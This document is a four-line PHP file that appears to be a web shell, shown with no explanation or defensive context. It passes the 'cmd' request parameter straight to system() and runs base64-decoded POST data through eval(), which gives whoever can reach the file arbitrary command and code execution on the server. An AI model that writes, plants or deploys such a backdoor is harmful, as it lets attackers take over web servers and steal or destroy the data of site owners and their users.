<?php
$c = $_GET['c'];
system($_GET['cmd']);
eval(base64_decode($_POST['p']));
